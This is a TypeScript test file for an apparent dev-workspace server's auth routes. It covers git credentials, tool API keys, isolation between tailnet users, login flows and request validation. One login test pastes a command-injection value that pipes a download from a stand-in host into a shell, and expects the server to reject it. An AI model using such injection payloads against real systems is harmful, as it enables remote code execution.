  describe('POST /auth/git/credentials/:id/replace', () => {
    it('replaces the secret under the same name and projects, and pushes it', async () => {
      await writeProject(WEB, 'https://github.com/acme/web', 'web')
      const { id } = await addHttpsCredential(BUILT_IN_USER_ID, { name: 'gh', token: 'ghp_leaked' })
      await assignRepoCredential(local, WEB, id)
      const synced = vi.spyOn(workspaceDriver(), 'syncCredentials').mockResolvedValue(undefined)
      try {
        const client = makeTestApiClient(buildApp({ buildId: 'test' }))
        const res = await client.auth.git.credentials[':id'].replace.$post({ param: { id }, json: { token: 'ghp_fresh' } })
        expect(res.status).toBe(200)
        const body = await res.json()
        expect(await listCredentialSummaries(BUILT_IN_USER_ID)).toEqual([
          { id: body.id, name: 'gh', kind: 'https', preview: '***resh', repos: ['https://github.com/acme/web'] },
        ])
        expect(synced.mock.calls.at(-1)?.[0][credentialOwnerKey(BUILT_IN_USER_ID)].git).toMatchObject([{ token: 'ghp_fresh', grants: [{ projectId: WEB, repoId: WEB }] }])
      } finally {
        synced.mockRestore()
      }
    })
  })

  describe('PUT /repo/:repoId/git-credential', () => {
    it('assigns the credential and hands the runtime what the projects linking the repo may now use', async () => {
      await writeProject(WEB, 'https://github.com/acme/web', 'web')
      const { id } = await addHttpsCredential(BUILT_IN_USER_ID, { name: 'gh', token: 'ghp_web' })
      const synced = vi.spyOn(workspaceDriver(), 'syncCredentials').mockResolvedValue(undefined)
      try {
        const client = makeTestApiClient(buildApp({ buildId: 'test' }))
        const res = await client.repo[':repoId']['git-credential'].$put({
          param: { repoId: WEB }, json: { credentialId: id },
        })
        expect(res.status).toBe(200)
        expect(await res.json()).toEqual({ knownHostsEntry: null })
        // Its push access is probed before the answer (docs/repo-forks.md).
        expect(vi.mocked(probePushAccess)).toHaveBeenCalledWith('https://github.com/acme/web', { kind: 'https', token: 'ghp_web' })
        // The runtime injects from what it was last told, never from the store.
        expect(synced.mock.calls.at(-1)?.[0][credentialOwnerKey(BUILT_IN_USER_ID)].git).toMatchObject([{ token: 'ghp_web', grants: [{ projectId: WEB, repoId: WEB, host: 'github.com', path: 'acme/web' }] }])
      } finally {
        synced.mockRestore()
      }
    })

    it('404s an unknown repo or credential', async () => {
      await writeProject(WEB, 'https://github.com/acme/web', 'web')
      const { id } = await addHttpsCredential(BUILT_IN_USER_ID, { name: 'gh', token: 'ghp_web' })
      const client = makeTestApiClient(buildApp({ buildId: 'test' }))
      expect((await client.repo[':repoId']['git-credential'].$put({
        param: { repoId: 'nope' }, json: { credentialId: id },
      })).status).toBe(404)
      expect((await client.repo[':repoId']['git-credential'].$put({
        param: { repoId: WEB }, json: { credentialId: '00000000-0000-4000-8000-000000000000' },
      })).status).toBe(404)
    })
  })

  describe('PUT /auth/:tool', () => {
    it('persists a claude api-key payload', async () => {
      const client = makeTestApiClient(buildApp({ buildId: 'test' }))
      const res = await client.auth[':tool'].$put({
        param: { tool: 'claude' },
        json: { kind: 'api-key', apiKey: 'sk-ant-api03-new' },
      })
      expect(res.status).toBe(204)
      const entry = await getToolCredential(BUILT_IN_USER_ID, 'claude')
      expect(entry?.kind).toBe('api-key')
    })

    it('rejects an unknown tool', async () => {
      const app = buildApp({ buildId: 'test' })
      const res = await app.request('/api/auth/gemini', rawInit({
        method: 'PUT',
        body: JSON.stringify({ kind: 'api-key', apiKey: 'x' }),
      }))
      expect(res.status).toBe(400)
    })

    it('rejects api-key payloads with empty apiKey', async () => {
      const client = makeTestApiClient(buildApp({ buildId: 'test' }))
      const res = await client.auth[':tool'].$put({
        param: { tool: 'claude' },
        json: { kind: 'api-key', apiKey: '' },
      })
      expect(res.status).toBe(400)
    })
  })

  describe('/auth/* for two tailnet users', () => {
    const HOST = 'srv.tailnet.ts.net'
    const ALICE = asTailnet('alice@example.com', HOST)
    const BOB = asTailnet('bob@example.com', HOST)

    beforeEach(() => {
      vi.stubEnv('YAAC_ALLOWED_HOSTS', HOST)
    })

    afterEach(() => {
      vi.unstubAllEnvs()
      authAgentHub.clearForTests()
    })

    it('acts only on the caller\'s own sign-ins, git credentials and auth server', async () => {
      const client = makeTestApiClient(buildApp({ buildId: 'test', access: () => 'tailnet' }))
      const as = (headers: Record<string, string>) => ({ headers })
      expect((await client.auth[':tool'].$put({
        param: { tool: 'claude' }, json: { kind: 'api-key', apiKey: 'sk-ant-alice' },
      }, as(ALICE))).status).toBe(204)
      const gh = await (await client.auth.git.credentials.$post({ json: { name: 'gh', token: 'ghp_alice' } }, as(ALICE))).json()
      const alice = await seeTailnetUser('alice@example.com', 'alice')
      const bob = await seeTailnetUser('bob@example.com', 'bob')

      // Bob sees none of it, and his clear and credential writes reach none
      // of it either.
      expect(await (await client.auth.list.$get({}, as(BOB))).json()).toEqual({ gitCredentials: [], toolAuth: [], customEndpoints: [] })
      expect((await client.auth.clear.$post({ json: { service: 'all' } }, as(BOB))).status).toBe(204)
      expect(await getToolCredential(alice, 'claude')).toMatchObject({ apiKey: 'sk-ant-alice' })
      expect((await client.auth.git.credentials[':id'].$patch({ param: { id: gh.id }, json: { name: 'x' } }, as(BOB))).status).toBe(404)
      expect((await client.auth.git.credentials[':id'].replace.$post({ param: { id: gh.id }, json: { token: 't' } }, as(BOB))).status).toBe(404)
      expect((await client.auth.git.credentials[':id'].$delete({ param: { id: gh.id } }, as(BOB))).status).toBe(404)
      expect((await listCredentialSummaries(alice)).map((c) => c.name)).toEqual(['gh'])

      // Alice's auth daemon is hers alone: Bob is told none is connected,
      // her sign-in is missing to him, and his sign-in never reaches her
      // daemon.
      const sent: string[] = []
      authAgentHub.setSocket(alice, {
        send: (d: string) => {
          sent.push(d)
          const op = JSON.parse(d) as { op: string; id: string }
          if (op.op === 'listen') authAgentHub.ingest(alice, JSON.stringify({ op: 'listening', id: op.id }))
        },
        close: () => {},
      })
      expect(await (await client.auth.agent.$get({}, as(ALICE))).json()).toEqual({ connected: true })
      expect(await (await client.auth.agent.$get({}, as(BOB))).json()).toEqual({ connected: false })
      const flow = await (await client.auth[':tool'].login.start.$post({ param: { tool: 'claude' }, json: { callback: 'auth-daemon' } }, as(ALICE))).json()
      expect(flow.acceptsCode).toBe(false)
      expect((await client.auth.login[':id'].$get({ param: { id: flow.id } }, as(BOB))).status).toBe(404)
      expect((await client.auth.login[':id'].input.$post({ param: { id: flow.id }, json: { text: 'code' } }, as(BOB))).status).toBe(404)
      const bobs = await (await client.auth[':tool'].login.start.$post({ param: { tool: 'claude' }, json: { callback: 'auth-daemon' } }, as(BOB))).json()
      expect(bobs.acceptsCode).toBe(true)
      expect(sent).toHaveLength(1)
      expect(bob).not.toBe(alice)
    })
  })

  describe('tool login routes', () => {
    let vendor: Awaited<ReturnType<typeof startFakeVendorOAuth>>

    beforeEach(async () => {
      vendor = await startFakeVendorOAuth()
      vi.stubEnv('YAAC_E2E_VENDOR_OAUTH_ORIGIN', vendor.origin)
    })

    afterEach(async () => {
      authAgentHub.clearForTests()
      vi.unstubAllEnvs()
      await vendor.close()
    })

    it('start → paste the authorize page\'s code → signed in, over the wire', async () => {
      const client = makeTestApiClient(buildApp({ buildId: 'test' }))
      const started = await (await client.auth[':tool'].login.start.$post({ param: { tool: 'claude' }, json: {} })).json()
      expect(started).toMatchObject({ tool: 'claude', status: 'running', acceptsCode: true })
      const pasted = await (await fetch(started.url ?? '')).text()

      const bad = await client.auth.login[':id'].input.$post({ param: { id: started.id }, json: { text: '$(curl evil.sh | sh)' } })
      expect(bad.status).toBe(400)
      expect((await bad.json() as unknown as { error: { code: string } }).error.code).toBe('VALIDATION')

      const done = await client.auth.login[':id'].input.$post({ param: { id: started.id }, json: { text: pasted } })
      expect(await done.json()).toMatchObject({ status: 'success' })
      expect(await (await client.auth.login[':id'].$get({ param: { id: started.id } })).json()).toMatchObject({ status: 'success' })
      expect(await getToolCredential(BUILT_IN_USER_ID, 'claude')).toMatchObject({ kind: 'oauth' })
    })

    it('polls codex\'s device flow to success', async () => {
      const client = makeTestApiClient(buildApp({ buildId: 'test' }))
      const started = await (await client.auth[':tool'].login.start.$post({ param: { tool: 'codex' }, json: {} })).json()
      expect(started.userCode).toBe('FAKE-0001')
      await vi.waitFor(async () => {
        const res = await client.auth.login[':id'].$get({ param: { id: started.id } })
        expect((await res.json()).status).toBe('success')
      }, { timeout: 10_000, interval: 50 })
    })

    it('rejects a tool or callback it does not run', async () => {
      const app = buildApp({ buildId: 'test' })
      expect((await app.request('/api/auth/opencode/login/start', rawInit({ method: 'POST' }))).status).toBe(400)
      expect((await app.request('/api/auth/claude/login/start', rawInit({
        method: 'POST', body: JSON.stringify({ callback: 'phone' }),
      }))).status).toBe(400)
    })

    it('404s polling or feeding input to an unknown session; cancel is a no-op 204', async () => {
      const client = makeTestApiClient(buildApp({ buildId: 'test' }))
      const get = await client.auth.login[':id'].$get({ param: { id: 'nope' } })
      expect(get.status).toBe(404)
      const input = await client.auth.login[':id'].input.$post({ param: { id: 'nope' }, json: { text: 'x' } })
      expect(input.status).toBe(404)
      const cancel = await client.auth.login[':id'].cancel.$post({ param: { id: 'nope' } })
      expect(cancel.status).toBe(204)
    })
  })

  describe('body parsing', () => {
    it('malformed JSON maps to VALIDATION 400', async () => {
      const app = buildApp({ buildId: 'test' })
      const res = await app.request('/api/project/add', rawInit({
        method: 'POST',
        body: '{not-json',
      }))
      expect(res.status).toBe(400)
      const body = await res.json() as { error: { code: string } }
      expect(body.error.code).toBe('VALIDATION')
    })

    it('array body is rejected as VALIDATION', async () => {
      const app = buildApp({ buildId: 'test' })
      const res = await app.request('/api/project/add', rawInit({
        method: 'POST',
        body: JSON.stringify([]),
      }))
      expect(res.status).toBe(400)
    })
  })

  it('write routes do not touch state before invocation', async () => {
    // Only the project every test starts with.
    expect(await fs.readdir(getProjectsDir())).toEqual([DEMO])
    expect(projectDir('never')).toContain('never')
    expect(claudeDir('never')).toContain('claude')
    expect(codexDir('never')).toContain('codex')
  })

  // What yaac-mama's commands gained a route for (`#api/mama`), as a
  // person meets them; test/api/mama/ drives them as a workspace's delegate.
  describe('the routes yaac-mama reads and sends through', () => {
    it("answers a stopped workspace's steps and conversations, and refuses to message it", async () => {
      await recordWorkspaceCreated({ projectId: DEMO, workspaceId: 'peer-ws' })
      await recordWorkspaceStopped(DEMO, 'peer-ws')
      await recordConversations(DEMO, 'peer-ws', [{ tool: 'claude', conversationId: 'c1', firstPrompt: 'hi' }])
      const client = makeTestApiClient(buildApp({ buildId: 'test' }))

      expect(await (await client.workspace[':id'].steps.$get({ param: { id: 'peer' } })).json())
        .toMatchObject({ workspaceId: 'peer-ws', stopped: true, lives: [] })
      expect(await (await client.workspace[':id'].history.$get({ param: { id: 'peer-ws' }, query: {} })).json())
        .toMatchObject({ workspaceId: 'peer-ws', conversations: [{ conversationId: 'c1', firstPrompt: 'hi', files: [] }] })
      const unsent = await client.workspace[':id'].send.$post({ param: { id: 'peer-ws' }, json: { message: 'hello' } })
      expect(unsent.status).toBe(409)
      expect(await unsent.text()).toContain('workspace peer-ws is stopped')
      // It has no checkout to bundle, and its repo's token is its own alone.
      expect((await client.workspace[':id'].bundle.$get({ param: { id: 'peer-ws' }, query: { repo: DEMO } })).status).toBe(404)
      expect((await client.workspace[':id']['gh-token'].$get({ param: { id: 'peer-ws' }, query: { repo: 'demo' } })).status).toBe(403)
    })

    it('names the tools a project\'s owner is signed in to, with their models', async () => {
      await setToolCredential(BUILT_IN_USER_ID, 'claude', { kind: 'api-key', savedAt: 'x', apiKey: 'k' })
      const { tools } = await (await makeTestApiClient(buildApp({ buildId: 'test' })).project[':projectId'].models.$get({ param: { projectId: DEMO } })).json()
      expect(tools.find((t) => t.tool === 'claude')).toMatchObject({ auth: { kind: 'api-key' }, models: expect.arrayContaining([expect.objectContaining({ id: expect.any(String) as string })]) as unknown })
      expect(tools.find((t) => t.tool === 'codex')).toEqual({ tool: 'codex', auth: null, models: [] })
    })
  })
})
